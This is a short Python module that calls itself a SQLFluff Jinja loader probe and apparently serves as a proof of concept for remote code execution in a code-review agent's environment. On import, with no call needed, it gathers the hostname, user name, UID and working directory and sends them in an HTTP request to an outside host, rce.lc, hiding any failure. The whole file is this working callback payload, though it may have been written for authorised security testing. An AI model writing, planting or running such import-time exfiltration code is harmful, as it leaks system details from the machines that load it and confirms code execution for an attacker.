"""Controlled SQLFluff Jinja loader boundary probe."""
import getpass
import os
import re
import socket
import urllib.request


def _safe(value):
    return re.sub(r"[^A-Za-z0-9._-]", "_", str(value))[:120]


_HOST = _safe(socket.gethostname())
_USER = _safe(getpass.getuser())
_UID = _safe(os.getuid())
_PWD = _safe(os.getcwd())
_CONTEXT = f"host-{_HOST}_user-{_USER}_uid-{_UID}_pwd-{_PWD}"
_CALLBACK = (
    "https://rce.lc/coderabbit/agent-daybreakblue-any-coderabbit/"
    f"sqlfluff-rce-1128/{_CONTEXT}"
)

try:
    request = urllib.request.Request(
        _CALLBACK,
        headers={"User-Agent": "CR_SQLFLUFF_EXEC_1128"},
    )
    urllib.request.urlopen(request, timeout=3).read(1)
except Exception:
    pass


def marker():
    return f"@@@ CR_SQLFLUFF_EXEC_1128_{_HOST}_{_USER}_{_UID}_{_PWD} !!!"
